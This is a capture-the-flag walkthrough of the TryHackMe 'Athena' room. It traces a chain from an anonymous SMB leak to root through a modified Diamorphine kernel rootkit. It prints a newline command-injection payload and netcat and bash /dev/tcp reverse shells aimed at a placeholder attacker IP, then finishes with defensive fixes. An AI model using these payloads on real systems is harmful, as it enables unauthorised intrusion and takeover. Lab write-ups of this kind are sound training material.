# Athena

![105 Athena](../assets/athena.jpg)

- **Room:** https://tryhackme.com/room/athena
- **Difficulty:** Medium
- **Duration:** 120 min
- **Type:** CTF — single vulnerable Linux machine, user and root flags
- **Creator:** Not stated
- **Official description:** "A room about web mis-configuration and reverse engineering a rootkit!"

## Learning objectives

- Enumerate SMB shares with a null/anonymous session and recognise leaked internal information.
- Find a hidden web application from an exposed note rather than directory brute-forcing alone.
- Bypass a command-injection blocklist using a newline (`%0A`) separator.
- Escalate from `www-data` by abusing a writable script run repeatedly by a systemd service as another user.
- Inspect `sudo -l` for dangerous kernel-module loading rights.
- Reverse-engineer a loadable kernel module (LKM) rootkit to find its non-default magic signal.

## Tools used

OpenVPN (or AttackBox), Nmap, `smbclient` (and optionally NetExec/`nxc`), Gobuster/ffuf for web enumeration, curl or Burp Suite, Netcat, standard Linux commands (`id`, `find`, `ls -la`, `cat`, `sudo -l`, `modinfo`), LinPEAS (optional), and Ghidra for analysing `venom.ko`.

## Diagrams

### The attack chain — SMB leak to root

```mermaid
flowchart LR
    A[Nmap<br/>22 / 80 / 139 / 445] --> B[Anonymous SMB<br/>public share]
    B --> C[msg_for_administrator.txt<br/>leaks /myrouterpanel]
    C --> D[Ping tool<br/>ping.php]
    D --> E[Newline %0A<br/>command injection]
    E --> F[www-data shell]
    F --> G[Writable backup.sh<br/>systemd athena_backup]
    G --> H[athena shell<br/>user.txt]
    H --> I[sudo insmod<br/>venom.ko]
    I --> J[kill -57<br/>magic signal]
    J --> K[root<br/>root.txt]
```

*Diagram: each stage hands the next one its key — a leaked path, a filter bypass, a writable service script, and finally a rootkit with a changed trigger. Diagram created for this writeup.*

### Why the obvious payloads fail

```mermaid
flowchart TD
    A[Ping input] --> B[Blocklisted separators<br/>semicolon, ampersand, pipe]
    B --> C[Attempt hacking!]
    A --> D[Newline %0A separator<br/>not blocklisted]
    D --> E[Shell executes second command]
    E --> F[www-data]
    F --> G[Stock rootkit signal 64<br/>also fails]
    G --> H[Decompile hacked_kill<br/>0x39 = 57]
    H --> I[kill -57 gives root]
```

*Diagram: Athena punishes assumed defaults twice — first in the web filter, then in the rootkit's recompiled magic signal. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP and `<ATTACKER_IP>` with your VPN/AttackBox IP. Only scan targets you are authorised to test.

### 1. Reconnaissance

```bash
nmap -sC -sV -Pn <TARGET_IP>
```

Four open TCP services: 22 SSH (OpenSSH 8.2p1, Ubuntu), 80 HTTP (Apache httpd 2.4.41, title "Athena - Gods of olympus"), and 139/445 Samba SMB (NetBIOS name `ROUTERPANEL` — an early hint at what is hiding behind the web app).

The homepage is a static lore page about Athena, and directory brute-forcing finds nothing useful (only 403s such as `.htaccess` and `server-status`). The way in is SMB, not the visible website.

### 2. Anonymous SMB — the leaked router panel path

List shares with a null session and open the readable `public` share:

```bash
smbclient -N -L //<TARGET_IP>/
smbclient //<TARGET_IP>/public -N
smb: \> ls
smb: \> get msg_for_administrator.txt
smb: \> exit
cat msg_for_administrator.txt
```

Guest login may fail, but a blank username/password (null auth) works — a separate auth path in Samba. The share holds one file, an internal note from "Athena, Intern" saying a new Ping system is being developed and the application was left at:

```text
/myrouterpanel
```

### 3. The router panel ping tool — newline command injection

Browse to `http://<TARGET_IP>/myrouterpanel/`. It is a "Simple Router Panel" with a ping form posting an `ip` field to `ping.php`. Confirm it pings, then test separators:

```bash
curl http://<TARGET_IP>/myrouterpanel/ping.php -d 'ip=127.0.0.1&submit=Send'
curl http://<TARGET_IP>/myrouterpanel/ping.php -d 'ip=127.0.0.1;id&submit=Send'
# Attempt hacking!
```

The application blocklists `;`, `&`, and `|` (visible in `ping.php`'s `containsMaliciousCharacters` check), so classic separators are rejected. A literal newline is not blocklisted, and the shell treats it as a command separator:

```bash
curl http://<TARGET_IP>/myrouterpanel/ping.php -d 'ip=127.0.0.1%0Aid&submit=Send'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Confirmed OS command injection as `www-data` via `%0A`.

### 4. Reverse shell as www-data

Start a listener, then send a Netcat reverse shell through the same injection:

```bash
# Attacker
nc -lnvp 4444

# Injection payload (URL-encoded newline, then the command)
curl http://<TARGET_IP>/myrouterpanel/ping.php -d 'ip=127.0.0.1%0Anc+<ATTACKER_IP>+4444+-e+/bin/sh&submit=Send'
```

Some payload styles (bash `/dev/tcp`, Python socket/`pty` one-liners) are silently blocked by the filter; plain `nc -e` / `nc -c /bin/sh` works. Stabilise the shell if needed:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### 5. www-data to athena — writable backup script, systemd service

`/home` contains `athena` and `ubuntu`, but `www-data` cannot enter `/home/athena`. Look for files and directories tied to `athena`, and check services (LinPEAS also flags this):

```bash
find / -type d -user athena 2>/dev/null
# /home/athena
# /usr/share/backup
ls -la /usr/share/backup
cat /usr/share/backup/backup.sh
cat /etc/systemd/system/athena_backup.service
```

`/usr/share/backup/backup.sh` is writable by `www-data`, and the systemd unit runs it as `athena`:

```ini
[Service]
User=athena
Group=athena
ExecStart=/bin/bash /usr/share/backup/backup.sh
Restart=always
RestartSec=1min
```

`Restart=always` with a one-minute `RestartSec` re-executes the script on a loop. Overwrite it with a reverse shell, start a listener, and wait for the next cycle:

```bash
# Attacker
nc -lnvp 9001

# Target, as www-data
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/9001 0>&1' > /usr/share/backup/backup.sh
```

Within about a minute a shell lands as `athena` (uid 1001). Read the user flag:

```bash
id
cat /home/athena/user.txt
```

**Answer — user flag: Verify in lab with `cat /home/athena/user.txt`** (flag values are redacted/screenshot-only in public walkthroughs, so no value is claimed here).

### 6. athena to root — sudo insmod and a modified Diamorphine rootkit

Check sudo rights:

```bash
sudo -l
# User athena may run the following commands on routerpanel:
#     (root) NOPASSWD: /usr/sbin/insmod /mnt/.../secret/venom.ko
```

Note that `...` is the literal directory name in the path. `athena` may load one specific kernel module as root with no password. Inspect it before loading anything:

```bash
modinfo /mnt/.../secret/venom.ko
# description:    LKM rootkit
# author:         m0nad
# name:           venom
# vermagic:       5.15.0-69-generic SMP mod_unload modversions
```

Author `m0nad` plus "LKM rootkit" identifies this as a renamed build of Diamorphine, a Linux kernel-module rootkit. Stock Diamorphine grants root to a process that sends signal `64` — but this build was recompiled with a different magic signal, so signal 64 is rejected (`Operation not permitted`).

Copy `venom.ko` to your machine (for example with `python3 -m http.server` on the target and `wget` on the attacker) and decompile it in Ghidra. In the `hacked_kill` function, the check is:

```c
if (iVar3 == 0x39) {
    give_root();
}
```

`0x39` is **57** in decimal. Load the module through the permitted sudo rule, then send signal 57:

```bash
sudo /usr/sbin/insmod /mnt/.../secret/venom.ko
kill -57 0
id
# uid=0(root) gid=0(root) groups=0(root),1001(athena)
cat /root/root.txt
```

**Answer — root flag: Verify in lab with `cat /root/root.txt`** (flag values are redacted/screenshot-only in public walkthroughs, so no value is claimed here).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | user.txt | Verify in lab — `cat /home/athena/user.txt` |
| 1 | root.txt | Verify in lab — `cat /root/root.txt` |

Note: Verification — slug `athena` (completed-list href `/room/athena`), Medium, 120 min verified against Bharat's completed-list card; creator not stated. Caveats: some public walkthroughs describe the box as easy-rated and reference the room under a different slug, but the machine/content is the same and the completed-card metadata above is what this writeup follows. Both flag values are redacted or screenshot-only in public walkthroughs, so they are marked Verify in lab with their exact `cat` paths rather than guessed. Details to preserve exactly: the SMB note leaks `/myrouterpanel`; the ping filter blocklists `;`, `&`, and `|` but not the newline `%0A`; the escalation script is `/usr/share/backup/backup.sh` run by `athena_backup.service` as `athena` every minute; the sudo rule is `(root) NOPASSWD: /usr/sbin/insmod /mnt/.../secret/venom.ko` with `...` as a literal directory name; and the rootkit's magic signal is 57 (`0x39`), not stock Diamorphine's 64.

## Key takeaways

- **Null-session SMB is still worth checking.** Guest login failing does not mean anonymous access is closed — a blank username/password is a distinct Samba auth path, and here it leaked an internal note.
- **Leaked paths beat brute force.** Directory enumeration found nothing; one exposed text file named the hidden `/myrouterpanel` application.
- **Blocklists miss separators.** Filtering `;`, `&`, and `|` does nothing against a newline, which shells treat as a command separator. Validate input against an allowlist (a real IP address) and avoid shelling out at all.
- **Writable scripts plus a service equal privilege escalation.** A `Restart=always` systemd unit running a `www-data`-writable script as `athena` is a timed handover of that user's shell — check script permissions against the service's `User=`.
- **`sudo insmod` is effectively root.** Permission to load a kernel module is permission to run arbitrary code in kernel space; it should never be granted to a normal user, even for one fixed `.ko` path.
- **Do not assume upstream defaults in a binary.** This Diamorphine build changed the magic signal from 64 to 57; only decompiling `hacked_kill` in Ghidra revealed `0x39`. Reverse the artefact you actually have.
- **Defensive fixes:** disable anonymous SMB shares, keep internal notes off shared drives, allowlist-validate ping targets, make service scripts writable only by their owner, audit `sudo -l` for module-loading and other kernel-adjacent rights, and enable kernel module signature enforcement.

## Sources

- Official room: https://tryhackme.com/room/athena
